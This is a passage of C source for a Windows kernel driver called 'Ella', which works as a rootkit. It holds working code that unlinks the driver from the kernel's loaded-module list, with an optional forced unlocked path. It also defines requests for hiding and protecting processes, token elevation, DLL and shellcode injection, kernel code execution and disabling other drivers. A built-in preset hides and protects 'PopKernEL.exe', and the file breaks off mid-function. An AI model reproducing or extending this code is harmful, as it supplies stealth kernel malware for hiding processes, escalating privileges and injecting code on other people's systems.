#pragma warning(disable: 4324)
#pragma warning(disable: 4242)
#pragma warning(disable: 4244)/* must be line 1 */
#include <ntifs.h>
#include <ntimage.h>
#include <fltKernel.h>
#include <ntstrsafe.h>
#pragma warning(push)
#pragma warning(disable: 4392)
#include <intrin.h>
#pragma warning(pop)
#pragma comment(lib, "fltMgr.lib")
#include <ellashared.h>

#pragma warning(disable: 4996)

#if defined(_M_X64) || defined(_WIN64)
C_ASSERT(sizeof(PTE_REQ) == 160);    // was 288
C_ASSERT(sizeof(MOD_REQ) == 144);    // was 272
C_ASSERT(sizeof(PTE_RES) == 40);
C_ASSERT(sizeof(MOD_RES) == 552);
C_ASSERT(sizeof(VAD_ENTRY) == 32);
C_ASSERT(sizeof(VAD_MAP_RES) == 40);
C_ASSERT(sizeof(HIDE_DRV_REQ) == 260);
C_ASSERT(sizeof(CR4_REQ) == 16);
C_ASSERT(sizeof(PHYS_REQ) == 16);
C_ASSERT(sizeof(PHYS_RES) == 8);
#endif

#ifndef _WINNT_
typedef unsigned long DWORD; typedef unsigned short WORD; typedef unsigned char BYTE;
typedef DWORD* PDWORD; typedef WORD* PWORD; typedef BYTE* PBYTE;


extern PLIST_ENTRY PsLoadedModuleList;

#endif
#ifndef PROCESS_TERMINATE
#define PROCESS_TERMINATE          0x0001
#define PROCESS_CREATE_THREAD      0x0002
#define PROCESS_VM_OPERATION       0x0008
#define PROCESS_VM_WRITE           0x0020
#define PROCESS_SET_INFORMATION    0x0200
#define PROCESS_SUSPEND_RESUME     0x0800
#endif
#ifndef FILE_ID_INFO_DEFINED
typedef struct _FILE_ID_INFO { ULONGLONG VolumeSerialNumber; FILE_ID_128 FileId; } FILE_ID_INFO, * PFILE_ID_INFO;
#define FILE_ID_INFO_DEFINED
#endif
static BOOLEAN PathIsProtectedFile(PCUNICODE_STRING P);
extern POBJECT_TYPE* IoDriverObjectType;

NTKERNELAPI PETHREAD NTAPI PsGetNextProcessThread(
    IN PEPROCESS Process,
    IN PETHREAD Thread OPTIONAL
);

typedef VOID(NTAPI* PKNORMAL_ROUTINE)(
    IN PVOID NormalContext,
    IN PVOID SystemArgument1,
    IN PVOID SystemArgument2
    );
extern POBJECT_TYPE* IoDriverObjectType;
static BOOLEAN PathIsProtectedFile(PCUNICODE_STRING P);



static PERESOURCE g_pPsLoadedModuleResource = NULL;
static PVOID g_DriverBase = NULL;





// Declare it yourself; the header does not provide it
NTKERNELAPI VOID KeFlushCurrentTbImmediately(VOID);

static ULONG_PTR NTAPI FlushTlbOnAllCpus(ULONG_PTR Context) {
    __invlpg((PVOID)Context);
    return 0;
}

#ifndef PEB_DEFINED
typedef struct _PEB_LDR_DATA {
    ULONG Length; BOOLEAN Initialized; PVOID SsHandle;
    LIST_ENTRY InLoadOrderModuleList, InMemoryOrderModuleList, InInitializationOrderModuleList;
} PEB_LDR_DATA, * PPEB_LDR_DATA;
typedef struct _PEB {
    BOOLEAN InheritedAddressSpace, ReadImageFileExecOptions, BeingDebugged, BitField;
    HANDLE Mutant; PVOID ImageBaseAddress; PPEB_LDR_DATA Ldr;
} PEB, * PPEB;
typedef struct _LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks, InMemoryOrderLinks, InInitializationOrderModuleList;
    PVOID DllBase, EntryPoint; ULONG SizeOfImage;
    UNICODE_STRING FullDllName, BaseDllName;
} LDR_DATA_TABLE_ENTRY, * PLDR_DATA_TABLE_ENTRY;
#define PEB_DEFINED
#endif
NTKERNELAPI PPEB NTAPI PsGetProcessPeb(IN PEPROCESS Process);
NTKERNELAPI CHAR* NTAPI PsGetProcessImageFileName(IN PEPROCESS Process);

static VOID BeginInternalFileOp(VOID);
static VOID EndInternalFileOp(VOID);




static NTSTATUS SafeReadVirtualU64(ULONG_PTR va, UINT64* out);
static NTSTATUS SafeWriteVirtualU64(ULONG_PTR va, UINT64 val);


static BOOLEAN LooksLikeEresource(PERESOURCE r) {
    if (!r) return FALSE;
    __try {
        PLIST_ENTRY fl = *(PLIST_ENTRY*)r;   /* SystemResourcesList.Flink */
        return (fl == (PLIST_ENTRY)r);
    }
    __except (EXCEPTION_EXECUTE_HANDLER) { return FALSE; }
}


static BOOLEAN AnsiStrEqual(PCSTR a, PCSTR b);
static BOOLEAN WideStrEqualCI(PCWSTR a, PCWSTR b);

static UNICODE_STRING g_EllaServiceKeyPath;




/* --- deny / kill-on-create --- */
#define ELLA_MAX_DENIED 32
#define DENY_NAME_LEN   260

typedef struct _DENY_ENTRY {
    WCHAR Suffix[DENY_NAME_LEN];
    BOOLEAN Active;
} DENY_ENTRY, * PDENY_ENTRY;

typedef struct _DENY_REQ {
    WCHAR Path[DENY_NAME_LEN];
    ULONG Action;
} DENY_REQ, * PDENY_REQ;

static NTSTATUS RegisterObCallbacks(VOID);
static OB_PREOP_CALLBACK_STATUS ObFilePreCallback(PVOID Ctx, POB_PRE_OPERATION_INFORMATION Info);

static DENY_ENTRY   g_DeniedPaths[ELLA_MAX_DENIED];
static ULONG        g_DeniedCount = 0;
static KSPIN_LOCK   g_DeniedLock;



#define DIR_TABLE_BASE_OFFSET 0x28

static NTSTATUS EnsureDirKernel(PCWSTR Dir);

static volatile LONG g_DriverHidden = 0;


static NTSTATUS SetProtection(HANDLE Pid, UCHAR Value);
static NTSTATUS GetProtection(HANDLE Pid, PUCHAR pValue);

#define HV_BUF_SIZE 20   /* must match the driver's literal */


/* ================================================================== */
/* Kernel API Declarations                                            */
/* ================================================================== */

#ifndef OriginalApcEnvironment
#define OriginalApcEnvironment 0
#endif

typedef ULONG KAPC_ENVIRONMENT;

typedef VOID(NTAPI* PKNORMAL_ROUTINE)(
    IN PVOID NormalContext,
    IN PVOID SystemArgument1,
    IN PVOID SystemArgument2
    );

typedef NTSTATUS(NTAPI* PFN_ZwCreateThreadEx)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, HANDLE,
    PVOID, PVOID, ULONG, ULONG_PTR, SIZE_T, SIZE_T, PVOID);

typedef struct _LDR_DATA_TABLE_ENTRY_X {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID      DllBase;
    PVOID      EntryPoint;
    ULONG      SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
    /* more fields follow in the real struct, but these are the ones
       your code touches — do not reorder or insert fields above these */
} LDR_DATA_TABLE_ENTRY_X, * PLDR_DATA_TABLE_ENTRY_X;

/* ---------------- Resolver ---------------- */

static PERESOURCE ResolvePsLoadedModuleResource(VOID) {
    if (g_pPsLoadedModuleResource) return g_pPsLoadedModuleResource;

    /* Method 1: exported variable */
    UNICODE_STRING name = RTL_CONSTANT_STRING(L"PsLoadedModuleResource");
    PERESOURCE res = (PERESOURCE)MmGetSystemRoutineAddress(&name);
    if (res) {
        g_pPsLoadedModuleResource = res;
        return res;
    }

    /* Method 2: scan near PsLoadedModuleList for idle ERESOURCE
       (first LIST_ENTRY points to itself) */
    PUCHAR base = (PUCHAR)PsLoadedModuleList;
    for (LONG off = -0x2000; off <= 0x2000; off += sizeof(PVOID)) {
        PUCHAR cand = base + off;
        if (((ULONG_PTR)cand & (sizeof(PVOID) - 1)) != 0) continue;
        __try {
            PLIST_ENTRY flink = *(PLIST_ENTRY*)cand;
            if (flink == (PLIST_ENTRY)cand) {
                if (!LooksLikeEresource((PERESOURCE)cand)) continue;
                g_pPsLoadedModuleResource = (PERESOURCE)cand;

                return g_pPsLoadedModuleResource;
            }
        }
        __except (EXCEPTION_EXECUTE_HANDLER) { /* skip bad page */ }
    }


    return NULL;
}

/* ---------------- Hide (safe + optional force) ---------------- */

static NTSTATUS HideDriverFromModuleListEx(PVOID DriverBase, BOOLEAN ForceUnsafe) {
    if (InterlockedCompareExchange(&g_DriverHidden, 1, 0) != 0)
        return STATUS_ELLA_ALREADY_HIDDEN;

    PERESOURCE pRes = ResolvePsLoadedModuleResource();
    if (!pRes && !ForceUnsafe) {
        InterlockedExchange(&g_DriverHidden, 0);
        return STATUS_ELLA_LOCK_UNAVAILABLE;
    }

    BOOLEAN found = FALSE;
    BOOLEAN locked = FALSE;

    __try {
        if (pRes) {
            KeEnterCriticalRegion();
            ExAcquireResourceExclusiveLite(pRes, TRUE);
            locked = TRUE;
        }
        else {
            DbgPrint("[Ella] WARNING: forcing unlink without lock\n");
        }

        PLDR_DATA_TABLE_ENTRY_X entry = (PLDR_DATA_TABLE_ENTRY_X)PsLoadedModuleList->Flink;

        while (entry != (PLDR_DATA_TABLE_ENTRY_X)PsLoadedModuleList) {
            PLDR_DATA_TABLE_ENTRY_X next = (PLDR_DATA_TABLE_ENTRY_X)entry->InLoadOrderLinks.Flink;

            if (entry->DllBase == DriverBase) {
                /* 1. InLoadOrderLinks */
                if (entry->InLoadOrderLinks.Flink && entry->InLoadOrderLinks.Blink &&
                    entry->InLoadOrderLinks.Flink->Blink == &entry->InLoadOrderLinks &&
                    entry->InLoadOrderLinks.Blink->Flink == &entry->InLoadOrderLinks) {
                    RemoveEntryList(&entry->InLoadOrderLinks);
                }

                /* 2. InMemoryOrderLinks */
                if (entry->InMemoryOrderLinks.Flink && entry->InMemoryOrderLinks.Blink &&
                    entry->InMemoryOrderLinks.Flink->Blink == &entry->InMemoryOrderLinks &&
                    entry->InMemoryOrderLinks.Blink->Flink == &entry->InMemoryOrderLinks) {
                    RemoveEntryList(&entry->InMemoryOrderLinks);
                }

                /* 3. InInitializationOrderLinks */
                if (entry->InInitializationOrderLinks.Flink && entry->InInitializationOrderLinks.Blink &&
                    entry->InInitializationOrderLinks.Flink->Blink == &entry->InInitializationOrderLinks &&
                    entry->InInitializationOrderLinks.Blink->Flink == &entry->InInitializationOrderLinks) {
                    RemoveEntryList(&entry->InInitializationOrderLinks);
                }

                /* Null them out so a second call is a no-op */
                entry->InLoadOrderLinks.Flink = NULL; entry->InLoadOrderLinks.Blink = NULL;
                entry->InMemoryOrderLinks.Flink = NULL; entry->InMemoryOrderLinks.Blink = NULL;
                entry->InInitializationOrderLinks.Flink = NULL; entry->InInitializationOrderLinks.Blink = NULL;

                found = TRUE;
                break;
            }
            entry = next;
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) { found = FALSE; }

    if (locked) {
        ExReleaseResourceLite(pRes);
        KeLeaveCriticalRegion();
    }

    if (found) return STATUS_SUCCESS;

    InterlockedExchange(&g_DriverHidden, 0); // allow retry
    return STATUS_NOT_FOUND;
}


static ULONG_PTR g_PteBase = 0;

static ULONG_PTR GetPteBase(VOID);
static NTSTATUS  SafeReadPhysicalU64(PHYSICAL_ADDRESS pa, UINT64* out);
static NTSTATUS  SafeWritePhysicalU64(PHYSICAL_ADDRESS pa, UINT64 val);
static NTSTATUS  SafeReadVirtualU64(ULONG_PTR va, UINT64* out);
static NTSTATUS  SafeWriteVirtualU64(ULONG_PTR va, UINT64 val);
static NTSTATUS  WalkPTE(HANDLE pid, ULONG_PTR va,
    ULONG_PTR* pte_va, UINT64* pte_val,
    UINT64* phys_addr, BOOLEAN* isLargePage);


static PVOID FindModuleAttached(PEPROCESS P, PCWSTR Name) {
    PPEB peb = (PPEB)PsGetProcessPeb(P);
    if (!peb) return NULL;
    PVOID res = NULL;
    __try {
        PPEB_LDR_DATA ldr = peb->Ldr;
        if (!ldr) return NULL;
        PLIST_ENTRY head = &ldr->InLoadOrderModuleList;
        for (PLIST_ENTRY it = head->Flink; it != head; it = it->Flink) {
            PLDR_DATA_TABLE_ENTRY e = CONTAINING_RECORD(it, LDR_DATA_TABLE_ENTRY, InLoadOrderLinks);
            if (e->BaseDllName.Buffer && e->BaseDllName.Length > 0) {
                WCHAR wb[64] = { 0 };
                ULONG c = e->BaseDllName.Length / 2; if (c > 63) c = 63;
                RtlCopyMemory(wb, e->BaseDllName.Buffer, c * 2);
                if (WideStrEqualCI(wb, Name)) { res = e->DllBase; break; }
            }
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) { res = NULL; }
    return res;
}


#ifndef SystemProcessInformation
#define SystemProcessInformation 5
#endif
#ifndef SystemModuleInformation
#define SystemModuleInformation  11
#endif

NTSTATUS NTAPI ZwQuerySystemInformation(ULONG, PVOID, ULONG, PULONG);
NTSTATUS NTAPI MmCopyVirtualMemory(PEPROCESS, PVOID, PEPROCESS, PVOID,
    SIZE_T, KPROCESSOR_MODE, PSIZE_T);

NTKERNELAPI
VOID
NTAPI
KeInitializeApc(
    IN PKAPC Apc,
    IN PVOID Thread,
    IN KAPC_ENVIRONMENT TargetEnvironment,
    IN PVOID KernelRoutine,
    IN PVOID RundownRoutine OPTIONAL,
    IN PKNORMAL_ROUTINE NormalRoutine OPTIONAL,
    IN KPROCESSOR_MODE Mode OPTIONAL,
    IN PVOID NormalContext OPTIONAL
);

NTKERNELAPI
BOOLEAN
NTAPI
KeInsertQueueApc(
    IN PKAPC Apc,
    IN PVOID SystemArgument1,
    IN PVOID SystemArgument2,
    IN KPRIORITY Increment
);

NTKERNELAPI
NTSTATUS
NTAPI
RtlCreateUserThread(
    IN PEPROCESS Process,
    IN PVOID SecurityDescriptor OPTIONAL,
    IN BOOLEAN CreateSuspended,
    IN ULONG StackZeroBits OPTIONAL,
    IN SIZE_T StackReserve OPTIONAL,
    IN SIZE_T StackCommit OPTIONAL,
    IN PVOID StartAddress,
    IN PVOID Parameter OPTIONAL,
    OUT PHANDLE ThreadHandle OPTIONAL,
    OUT PVOID ClientId OPTIONAL
);


// IOCTLS IN SHARED HEADER! 

#define MAX_BOOT_ENTRIES 10
#define BOOT_NAME_LEN    64
#define BOOT_ACT_PROTECT     0x001
#define BOOT_ACT_UNPROTECT   0x002
#define BOOT_ACT_SUSPEND     0x004
#define BOOT_ACT_RESUME      0x008
#define BOOT_ACT_KILL        0x010
#define BOOT_ACT_HIDE        0x020
#define BOOT_ACT_UNHIDE      0x040
#define BOOT_ACT_ELEVATE     0x080
#define BOOT_ACT_DELEVATE    0x100
#define BOOT_ACT_DENY        0x200   
#define BOOT_ACT_ALLOW       0x400
#define BOOT_ACT_DRV_LOAD    0x800
#define BOOT_ACT_DRV_UNLOAD  0x1000
#define BOOT_ACT_DRV_NEUTER  0x2000

#define ELLA_MAX_PROTECTED   8
#define ELLA_DUMP_MAX_BYTES  (512LL * 1024 * 1024)

#define PFLAG_HIDDEN     0x01
#define PFLAG_PROTECTED  0x02
#define PFLAG_SUSPENDED  0x04
#define PFLAG_ELEVATED   0x08

typedef struct _PROC_REQ { HANDLE Pid; UCHAR Value; UCHAR Force; UCHAR Pad[6]; } PROC_REQ, * PPROC_REQ;
typedef struct _DUMP_REQ { HANDLE Pid; ULONG RegionCount; ULONG Pad; WCHAR OutPath[260]; } DUMP_REQ, * PDUMP_REQ;
typedef struct _REGION_RANGE { ULONG_PTR Base; SIZE_T Size; } REGION_RANGE, * PREGION_RANGE;
#define DRV_NAME_LEN 128
#define DRV_PATH_LEN 260
typedef struct _BOOT_ENTRY {
    WCHAR Name[BOOT_NAME_LEN];
    ULONG Actions;
    UCHAR ProtectValue;
    UCHAR Pad[3];
    WCHAR DrvPath[DRV_PATH_LEN];
} BOOT_ENTRY, * PBOOT_ENTRY;
typedef struct _BOOT_CONFIG { ULONG Count; ULONG Pad; BOOLEAN UserModified; UCHAR Pad2[3]; BOOT_ENTRY Entries[MAX_BOOT_ENTRIES]; } BOOT_CONFIG, * PBOOT_CONFIG;
typedef struct _INJECT_REQ { HANDLE Pid; WCHAR DllPath[260]; } INJECT_REQ, * PINJECT_REQ;
typedef struct _SHELLCODE_REQ {
    HANDLE Pid;
    ULONG  CodeLen;
    ULONG  Pad;
    /* Code follows immediately after this struct in the input buffer */
} SHELLCODE_REQ, * PSHELLCODE_REQ;

typedef struct _KEXEC_REQ {
    ULONG  CodeLen;
    ULONG  Flags;   /* bit 0 = attach to Pid; reserved otherwise */
    HANDLE Pid;
    ULONG  Pad;
    /* Code follows immediately after this struct in the input buffer */
} KEXEC_REQ, * PKEXEC_REQ;
typedef struct _ELLA_FID {
    ULONGLONG   VolumeSerialNumber;
    FILE_ID_128 Id;
    BOOLEAN     Valid;
} ELLA_FID, * PELLA_FID;
typedef struct _ELLA_SPI_PREFIX {
    ULONG NextEntryOffset, NumberOfThreads;
    LARGE_INTEGER WorkingSetPrivateSize;
    ULONG HardFaultCount, NumberOfThreadsHighWatermark;
    ULONGLONG CycleTime;
    LARGE_INTEGER CreateTime, UserTime, KernelTime;
    UNICODE_STRING ImageName; KPRIORITY BasePriority; HANDLE UniqueProcessId;
} ELLA_SPI_PREFIX, * PELLA_SPI_PREFIX;

#define HV_BUF_SIZE 20   /* 4 present + 13 vendor + 3 pad */



typedef struct _DRV_ENTRY {
    WCHAR   ServiceName[DRV_NAME_LEN];
    WCHAR   ImagePath[DRV_PATH_LEN];
    ULONG   Type;
    ULONG   Start;
    ULONG   State;
    BOOLEAN Loaded;
    BOOLEAN Neutered;
    UCHAR   Pad[2];
} DRV_ENTRY, * PDRV_ENTRY;

typedef struct _DRV_LIST_HDR {
    ULONG     Count;
    ULONG     Pad;
    DRV_ENTRY Entries[1];
} DRV_LIST_HDR, * PDRV_LIST_HDR;

typedef struct _DRV_REQ {
    WCHAR Name[DRV_NAME_LEN];
    WCHAR Path[DRV_PATH_LEN];
    ULONG Flags;
    ULONG Pad;
} DRV_REQ, * PDRV_REQ;

#define ELLA_MAX_NEUTERED 32
typedef struct _NEUTERED_ENTRY {
    WCHAR   Name[DRV_NAME_LEN];
    PVOID   DrvObject;
    BOOLEAN Active;
} NEUTERED_ENTRY;

#define ELLA_MEM_MAX 0x100000



#define PROC_NAME_LEN 16

typedef struct _PROC_ENTRY {
    HANDLE     Pid;
    HANDLE     ParentPid;
    LONGLONG   CreateTime;
    ULONG      Flags;
    ULONG      ThreadCount;
    ULONG      WorkingSetBytes;
    CHAR       ImageName[PROC_NAME_LEN];
    UCHAR      Pad[3];
} PROC_ENTRY, * PPROC_ENTRY;

typedef struct _PROC_LIST_HDR {
    ULONG      Count;
    ULONG      Pad;
    PROC_ENTRY Entries[1];
} PROC_LIST_HDR, * PPROC_LIST_HDR;

#define ELLA_MAX_HIDDEN 64
typedef struct _HIDDEN_ENTRY {
    HANDLE   Pid;
    LONGLONG CreateTime;
    BOOLEAN  Active;
} HIDDEN_ENTRY;



static NTSTATUS BuildProcessList(PPROC_LIST_HDR hdr, ULONG maxEntries) {
    UNREFERENCED_PARAMETER(hdr);
    UNREFERENCED_PARAMETER(maxEntries);
    return STATUS_NOT_IMPLEMENTED;
}

static NEUTERED_ENTRY g_Neutered[ELLA_MAX_NEUTERED];
static KSPIN_LOCK     g_NeuteredLock;
static HIDDEN_ENTRY   g_Hidden[ELLA_MAX_HIDDEN];
static KSPIN_LOCK     g_HiddenLock;
static KEVENT           g_ReElevateStop;
static volatile LONG    g_InternalFileOp = 0;
static volatile LONG    g_InternalFileOpTid = 0;
static PDEVICE_OBJECT   g_DeviceObject = NULL;
static LARGE_INTEGER    g_RegCookie = { 0 };
static PVOID            g_ObProcessHandle = NULL;
static KSPIN_LOCK       g_SavedTokensLock, g_ProtectedLock, g_BootConfigLock, g_ProtectedIdsLock;

static BOOLEAN IsInternalFileOp(VOID) {
    return InterlockedCompareExchange(&g_InternalFileOp, 0, 0) != 0 &&
        g_InternalFileOpTid == (LONG)(ULONG_PTR)PsGetCurrentThreadId();

}

typedef NTSTATUS(NTAPI* pPsSuspendProcess)(PEPROCESS);
typedef NTSTATUS(NTAPI* pPsResumeProcess)(PEPROCESS);

static pPsSuspendProcess g_PsSuspendProcess = NULL;
static pPsResumeProcess  g_PsResumeProcess = NULL;

static BOOLEAN          g_RegCallbackRegistered = FALSE;
static volatile BOOLEAN g_ProtectionDisabled = FALSE;
static volatile LONG    g_InternalRegOp = 0;
static volatile LONG    g_InternalRegOpTid = 0;
static HANDLE           g_ProtectedPid = NULL;
static LONGLONG         g_ProtectedCreateTime = 0;
static ACCESS_MASK      g_ProcessStripMask =
PROCESS_TERMINATE | PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION |
PROCESS_VM_WRITE | PROCESS_SET_INFORMATION | PROCESS_SUSPEND_RESUME;
static BOOT_CONFIG      g_BootConfig;
static PFLT_FILTER      g_Filter = NULL;
static ELLA_FID         g_ProtectedIds[ELLA_MAX_PROTECTED];
static ULONG            g_ProtectedIdCount = 0;
static PEX_PUSH_LOCK    g_PspActiveProcessLock = NULL;

typedef struct _SAVED_TOKEN_ENTRY { HANDLE Pid; PACCESS_TOKEN OldToken; } SAVED_TOKEN_ENTRY;
static SAVED_TOKEN_ENTRY g_SavedTokens[64];

typedef NTSTATUS(NTAPI* pPsSuspendProcess)(PEPROCESS);
typedef NTSTATUS(NTAPI* pPsResumeProcess)(PEPROCESS);



static PVOID g_DrvObHandle = NULL;

static HANDLE   g_BootAppliedPid[MAX_BOOT_ENTRIES] = { 0 };
static LONGLONG g_BootAppliedCt[MAX_BOOT_ENTRIES] = { 0 };
static BOOLEAN  g_BootAppliedFlag[MAX_BOOT_ENTRIES] = { FALSE };

static PVOID FindExportInModule(PVOID, PCSTR);

static BOOT_ENTRY g_PresetEntries[] = {
    { L"PopKernEL.exe", BOOT_ACT_PROTECT | BOOT_ACT_HIDE, 0x62,{ 0 } },
};
static const ULONG g_PresetCount = ARRAYSIZE(g_PresetEntries);

typedef struct _ELLA_THREAD_OFF {
    ULONG ThreadListHeadInEprocess;   /* offset of ThreadListHead in _EPROCESS   */
    ULONG ThreadListEntryInEthread;   /* offset of ThreadListEntry in _ETHREAD   */
} ELLA_THREAD_OFF;

static ELLA_THREAD_OFF g_ThreadOff = { 0, 0 };

static VOID ResolveThreadOffsets(VOID) {
    if (g_ThreadOff.ThreadListHeadInEprocess && g_ThreadOff.ThreadListEntryInEthread)
        return;

    ULONG eprocOff = 0x30;   /* default: Win10 22H2 / Win11 22H2 */
    ULONG ethrOff = 0x2F8;

    RTL_OSVERSIONINFOW vi = { sizeof(vi) };
    if (NT_SUCCESS(RtlGetVersion(&vi))) {
        ULONG b = vi.dwBuildNumber;
        if (b >= 22000) { eprocOff = 0x30; ethrOff = 0x2F8; }  /* Win11 */
        else if (b >= 19041) { eprocOff = 0x30; ethrOff = 0x2F8; }  /* Win10 2004..22H2 */
        else if (b >= 18362) { eprocOff = 0x30; ethrOff = 0x2F8; }
        /* else: keep defaults */
    }

    g_ThreadOff.ThreadListHeadInEprocess = eprocOff;
    g_ThreadOff.ThreadListEntryInEthread = ethrOff;
}

/* Returns the Nth (1-based) thread, reference held. Caller must deref. */
static PETHREAD EllaThreadByIndex(PEPROCESS proc, ULONG idx) {
    if (!proc || idx == 0) return NULL;
    ResolveThreadOffsets();

    PLIST_ENTRY head = (PLIST_ENTRY)((PUCHAR)proc + g_ThreadOff.ThreadListHeadInEprocess);
    PLIST_ENTRY entry;
    ULONG seen = 0;
    PETHREAD result = NULL;

    __try {
        entry = head->Flink;
        while (entry != head) {
            PETHREAD t = (PETHREAD)((PUCHAR)entry - g_ThreadOff.ThreadListEntryInEthread);
            if (ObReferenceObjectSafe(t)) {
                seen++;
                if (seen == idx) { result = t; break; }
                ObDereferenceObject(t);
            }
            entry = entry->Flink;
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) { result = NULL; }
    return result;
}

static ULONG EllaCountThreads(PEPROCESS proc) {
    if (!proc) return 0;
    ResolveThreadOffsets();

    PLIST_ENTRY head = (PLIST_ENTRY)((PUCHAR)proc + g_ThreadOff.ThreadListHeadInEprocess);
    PLIST_ENTRY entry;
    ULONG n = 0;

    __try {
        entry = head->Flink;
        while (entry != head) {
            PETHREAD t = (PETHREAD)((PUCHAR)entry - g_ThreadOff.ThreadListEntryInEthread);
            if (ObReferenceObjectSafe(t)) { n++; ObDereferenceObject(t); }
            entry = entry->Flink;
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) { n = 0; }
    return n;
}


static PVOID FindExportInModule(PVOID ModuleBase, PCSTR ExportName) {
    if (!ModuleBase || !ExportName) return NULL;

    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)ModuleBase;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;

    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((PUCHAR)ModuleBase + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;

    IMAGE_DATA_DIRECTORY expDir =
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!expDir.VirtualAddress || !expDir.Size) return NULL;

    PIMAGE_EXPORT_DIRECTORY exports =
        (PIMAGE_EXPORT_DIRECTORY)((PUCHAR)ModuleBase + expDir.VirtualAddress);

    PULONG  names = (PULONG)((PUCHAR)ModuleBase + exports->AddressOfNames);
    PULONG  funcs = (PULONG)((PUCHAR)ModuleBase + exports->AddressOfFunctions);
    PUSHORT ordinals = (PUSHORT)((PUCHAR)ModuleBase + exports->AddressOfNameOrdinals);

    for (ULONG i = 0; i < exports->NumberOfNames; i++) {
        PCSTR name = (PCSTR)((PUCHAR)ModuleBase + names[i]);
        if (strcmp(name, ExportName) == 0)
            return (PVOID)((PUCHAR)ModuleBase + funcs[ordinals[i]]);
    }
    return NULL;
}

/* ================================================================== */
/* File logging                                                        */
/* ================================================================== */
static volatile LONG  g_LogEnabled = 1;
static KMUTEX         g_LogMutex;
static HANDLE         g_LogFileHandle = NULL;
static LARGE_INTEGER  g_LogFileOffset = { 0 };

#define ELLA_LOG_PATH       L"\\SystemRoot\\System32\\Ella.log"
#define ELLA_LOG_MAX_BYTES  (64 * 1024 * 1024)

static VOID EllaLogClose(VOID) {
    if (g_LogFileHandle) {
        ZwClose(g_LogFileHandle);
        g_LogFileHandle = NULL;
        g_LogFileOffset.QuadPart = 0;
    }
}

static VOID EllaLogImpl(const char* fmt, ...) {
    if (InterlockedCompareExchange(&g_LogEnabled, 0, 0) == 0) return;
    if (KeGetCurrentIrql() != PASSIVE_LEVEL) return;

    char msg[448];
    va_list args;
    va_start(args, fmt);
    RtlStringCbVPrintfA(msg, sizeof(msg), fmt, args);
    va_end(args);

    LARGE_INTEGER sysTime;
    KeQuerySystemTime(&sysTime);
    char out[512];
    RtlStringCbPrintfA(out, sizeof(out), "[%010llu] %s",
        (unsigned long long)(sysTime.QuadPart / 10000000LL), msg);

    SIZE_T len = 0;
    RtlStringCbLengthA(out, sizeof(out), &len);

    KeWaitForSingleObject(&g_LogMutex, Executive, KernelMode, FALSE, NULL);

    /* Rotate if over the size cap. */
    if (g_LogFileOffset.QuadPart >= ELLA_LOG_MAX_BYTES) {
        EllaLogClose();
    }

    if (!g_LogFileHandle) {
        UNICODE_STRING path;
        RtlInitUnicodeString(&path, ELLA_LOG_PATH);
        OBJECT_ATTRIBUTES oa = { sizeof(oa) };
        InitializeObjectAttributes(&oa, &path, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
        IO_STATUS_BLOCK iosb = { 0 };
        NTSTATUS cs = ZwCreateFile(&g_LogFileHandle,
            FILE_WRITE_DATA | SYNCHRONIZE, &oa, &iosb,
            NULL, FILE_ATTRIBUTE_NORMAL,
            FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
            FILE_OPEN_IF, FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);
        if (!NT_SUCCESS(cs)) {
            g_LogFileHandle = NULL;
            KeReleaseMutex(&g_LogMutex, FALSE);
            return;
        }
        FILE_STANDARD_INFORMATION fsi = { 0 };
        if (NT_SUCCESS(ZwQueryInformationFile(g_LogFileHandle, &iosb, &fsi, sizeof(fsi), FileStandardInformation)))
            g_LogFileOffset.QuadPart = fsi.EndOfFile.QuadPart;
    }

    if (g_LogFileHandle) {
        IO_STATUS_BLOCK iosb2 = { 0 };
        ZwWriteFile(g_LogFileHandle, NULL, NULL, NULL, &iosb2, out, (ULONG)len, &g_LogFileOffset, NULL);
        g_LogFileOffset.QuadPart += (LONGLONG)len;
    }

    KeReleaseMutex(&g_LogMutex, FALSE);
}

#define ELLA_LOG(...) do { DbgPrint(__VA_ARGS__); EllaLogImpl(__VA_ARGS__); } while (0)

/* ================================================================== */
/* Small helpers                                                       */
/* ================================================================== */
static SIZE_T KWcsLen(PCWSTR s) { SIZE_T n = 0; if (!s) return 0; while (s[n]) n++; return n; }
static BOOLEAN WideStrEqualCI(PCWSTR a, PCWSTR b) {
    if (!a || !b) return FALSE;
    for (;;) {
        WCHAR ca = *a++, cb = *b++;
        if (ca >= L'A' && ca <= L'Z') ca = (WCHAR)(ca + 32);
        if (cb >= L'A' && cb <= L'Z') cb = (WCHAR)(cb + 32);
        if (ca != cb) return FALSE;
        if (!ca) return TRUE;
    }
}
static BOOLEAN AnsiStrEqualCI(PCSTR a, PCSTR b) {
    if (!a || !b) return FALSE;
    for (;;) {
        CHAR ca = *a++, cb = *b++;
        if (ca >= 'A' && ca <= 'Z') ca = (CHAR)(ca + 32);
        if (cb >= 'A' && cb <= 'Z') cb = (CHAR)(cb + 32);
        if (ca != cb) return FALSE;
        if (!ca) return TRUE;
    }
}
static BOOLEAN AnsiStrEqual(PCSTR a, PCSTR b) {
    if (!a || !b) return FALSE;
    while (*a && *b && *a == *b) { a++; b++; }
    return *a == *b;
}
static BOOLEAN PathEndsWithComponent(PCUNICODE_STRING Full, PCWSTR Component) {
    if (!Full || !Full->Buffer || !Component) return FALSE;
    UNICODE_STRING c; RtlInitUnicodeString(&c, Component);
    if (Full->Length < c.Length) return FALSE;
    UNICODE_STRING t;
    t.Buffer = (PWCH)((PUCHAR)Full->Buffer + Full->Length - c.Length);
    t.Length = c.Length; t.MaximumLength = c.Length;
